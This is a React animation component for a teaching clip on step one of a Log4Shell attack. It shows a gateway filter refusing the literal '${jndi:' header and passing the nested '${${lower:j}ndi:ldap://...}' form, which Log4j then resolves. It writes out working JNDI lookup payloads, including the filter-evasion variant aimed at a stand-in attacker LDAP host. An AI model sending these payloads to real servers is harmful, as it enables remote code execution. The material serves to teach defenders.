'use client';

import { useCallback } from 'react';
import gsap from 'gsap';
import { AnimeClipStage, type ClipTimelineApi } from '../../AnimeClipStage';
import { FilmBackdrop } from '../../FilmBackdrop';
import { clipPace } from '../../clipPace';
import { CELL, INK, Strip, T } from './parts';

/** Two texts run at the same filter. One bounces, one slips through. */

const PATTERN = '${jndi:';
const NESTED = '${${lower:j}ndi:';
const GATE = 520;

const BEATS = [
  {
    id: 0,
    tag: '01',
    title: 'The filter compares the header character by character',
    story: 'The gatekeeper holds a stencil of one forbidden word over every text that arrives.',
    technical: 'EDGE-GW-02 searches the header X-Api-Version for the seven characters ${jndi:',
  },
  {
    id: 1,
    tag: '02',
    title: 'Request 1 fits the stencil and is refused',
    story: 'All seven characters fit, so the text goes back to where it came from.',
    technical: 'Request 1: ${jndi:ldap://198.51.100.42:1389/a}, answered with HTTP 403.',
  },
  {
    id: 2,
    tag: '03',
    title: 'Request 2 does not fit at any place and passes',
    story: 'The second text says the same in a roundabout way. The stencil finds no place where it fits.',
    technical: 'Request 2: ${${lower:j}ndi:ldap://… does not match and goes on to port 8080. The 200 comes later from the service.',
  },
  {
    id: 3,
    tag: '04',
    title: 'Only the server turns it into the forbidden text',
    story: 'Behind the gate the inner part is worked out first, and the forbidden word appears after all.',
    technical: 'Log4j replaces ${lower:j} by j. The result ${jndi: exists only inside APP-JVM-01.',
  },
];

const CAMERAS = [
  { id: 'WHOLE WAY', transform: 'scale(1)' },
  { id: 'STENCIL', transform: 'scale(1.4) translate(-2%, 12%)' },
  { id: 'SERVER', transform: 'scale(1.4) translate(-12%, -13%)' },
];

export function Log4jStep1IngressClip() {
  const build = useCallback(({ q, setBeat }: ClipTimelineApi) => {
    const tl = gsap.timeline({ defaults: { ease: 'power2.inOut' } });
    const inner = [2, 3, 4, 5, 6, 7, 8, 9, 11].map((i) => `.nested-${i}`).join(',');

    gsap.set(q('.one'), { x: 60, y: 210, autoAlpha: 1 });
    gsap.set(q('.two'), { x: 30, y: 210, autoAlpha: 0 });
    gsap.set(q('.stamp-403, .stamp-200, .log-line, .cross, .done'), { autoAlpha: 0 });
    gsap.set(q('.plain-box, .nested-box'), { attr: { stroke: INK.line } });
    gsap.set(q('.nested'), { x: 0, autoAlpha: 1 });

    tl.addLabel('beat0', 0).call(() => setBeat(0), [], 'beat0');
    tl.to(q('.one'), { x: GATE, duration: clipPace.travel }, 'beat0+=0.3');
    [...PATTERN].forEach((_, i) => {
      tl.to(q(`.plain-${i} rect, .stencil-${i} rect`), { attr: { stroke: INK.red }, duration: 0.2 }, `beat0+=${1.7 + i * 0.26}`);
    });
    tl.to({}, { duration: clipPace.hold });

    tl.addLabel('beat1').call(() => setBeat(1), [], 'beat1');
    tl.to(q('.stamp-403'), { autoAlpha: 1, duration: 0.3 }, 'beat1');
    tl.to(q('.one'), { x: 60, duration: clipPace.teach, ease: 'back.out(1.1)' }, 'beat1+=0.5');
    tl.to(q('.log-403'), { autoAlpha: 1, duration: 0.4 }, 'beat1+=1.6');
    tl.to({}, { duration: clipPace.hold });
    tl.to(q('.one, .stamp-403'), { autoAlpha: 0, duration: 0.4 });
    tl.set(q('.stencil rect'), { attr: { stroke: INK.amber } });

    tl.addLabel('beat2').call(() => setBeat(2), [], 'beat2');
    tl.set(q('.two'), { autoAlpha: 1 }, 'beat2');
    tl.to(q('.two'), { x: GATE, duration: clipPace.travel }, 'beat2+=0.3');
    tl.to(q('.nested-0 rect, .nested-1 rect'), { attr: { stroke: INK.red }, duration: 0.25, stagger: 0.25 }, 'beat2+=1.7');
    tl.to(q('.cross'), { autoAlpha: 1, duration: 0.3 }, 'beat2+=2.3');
    tl.to({}, { duration: 1 });
    tl.set(q('.cross'), { autoAlpha: 0 });
    tl.to(q('.nested-box'), { attr: { stroke: INK.green }, duration: 0.3 });
    tl.to(q('.two'), { x: 700, duration: clipPace.teach });
    tl.to(q('.stamp-200, .log-200'), { autoAlpha: 1, duration: 0.4 }, '<0.8');
    tl.to({}, { duration: clipPace.hold });

    tl.addLabel('beat3').call(() => setBeat(3), [], 'beat3');
    tl.to(q('.two'), { y: 468, x: 650, duration: clipPace.travel }, 'beat3');
    tl.to(q(inner), { autoAlpha: 0, duration: clipPace.teach }, 'beat3+=1.4');
    // The letter j moves left by eight places, the rest closes the gap of nine.
    tl.to(q('.nested-10'), { x: -8 * CELL, duration: clipPace.teach }, 'beat3+=2.2');
    tl.to(q('.nested-12, .nested-13, .nested-14, .nested-15'), { x: -9 * CELL, duration: clipPace.teach }, 'beat3+=2.2');
    tl.to(q('.nested-box'), { attr: { stroke: INK.red }, duration: 0.4 }, 'beat3+=4');
    tl.to(q('.done'), { autoAlpha: 1, duration: 0.5 }, 'beat3+=4');
    tl.to({}, { duration: clipPace.end });
    return tl;
  }, []);

  return (
    <AnimeClipStage testId="technical-clip-log4j-step1" stageLabel="STEP #1" mitreId="T1190" beats={BEATS} cameras={CAMERAS} build={build}>
      <svg viewBox="0 0 1200 640" className="block h-full w-full" role="img" aria-label="A text filter refuses the plain lookup text and lets the nested form pass">
        <FilmBackdrop prefix="l4s1" />
        <T x={60} y={62} fill={INK.red} fontWeight={700}>FROM 198.51.100.42</T>
        <T x={60} y={88} fill={INK.dim}>header X-Api-Version</T>

        <rect x={494} y={36} width={248} height={270} rx={14} fill="#2a1f07" fillOpacity={0.55} stroke={INK.amber} strokeWidth={2.4} />
        <T x={618} y={64} textAnchor="middle" fill={INK.amber} fontWeight={700}>EDGE-GW-02</T>
        <T x={618} y={90} textAnchor="middle" fill={INK.dim}>searches for this text</T>
        <g transform={`translate(${GATE} 118)`}>
          <Strip text={PATTERN} name="stencil" stroke={INK.amber} fill="#3b2a06" />
        </g>
        <line x1={0} y1={270} x2={1200} y2={270} stroke={INK.line} strokeWidth={2} strokeDasharray="4 8" />

        <rect x={590} y={384} width={580} height={226} rx={16} fill={INK.panel} stroke={INK.sky} strokeWidth={2.4} />
        <T x={614} y={416} fill={INK.sky} fontWeight={700}>APP-JVM-01</T>
        <T x={740} y={416} fill={INK.dim}>Log4j evaluates the text</T>

        <g className="one"><Strip text={PATTERN} name="plain" /></g>
        <g className="two"><Strip text={NESTED} name="nested" /></g>

        <T className="cross" x={GATE + 2.5 * CELL} y={192} textAnchor="middle" fill={INK.sky} fontWeight={700} size={22}>≠</T>
        <T className="stamp-403" x={618} y={294} textAnchor="middle" fill={INK.red} fontWeight={700} size={20}>403 REFUSED</T>
        <T className="stamp-200" x={618} y={294} textAnchor="middle" fill={INK.green} fontWeight={700} size={20}>FORWARDED</T>
        <T className="done" x={650} y={550} fill={INK.red} fontWeight={700}>{'This is the text the gateway'}</T>
        <T className="done" x={650} y={576} fill={INK.red} fontWeight={700}>{'was looking for.'}</T>

        <rect x={30} y={384} width={530} height={226} rx={16} fill={INK.panel} stroke={INK.line} strokeWidth={2} />
        <T x={54} y={416} fill={INK.dim} fontWeight={700}>EDGE-GW-02 access.log</T>
        <T className="log-line log-403" x={54} y={466} size={16}>{'"GET /api/v2/health" '}<tspan fill={INK.red} fontWeight={700}>403</tspan></T>
        <T className="log-line log-403" x={54} y={490} size={16} fill={INK.dim}>{'"${jndi:ldap://198.51.100.42:1389/a}"'}</T>
        <T className="log-line log-200" x={54} y={544} size={16}>{'"GET /api/v2/health" '}<tspan fill={INK.green} fontWeight={700}>200</tspan>{'  (answer of the service)'}</T>
        <T className="log-line log-200" x={54} y={568} size={16} fill={INK.dim}>{'"${${lower:j}ndi:ldap://198.51.100.42:1389/a}"'}</T>
      </svg>
    </AnimeClipStage>
  );
}
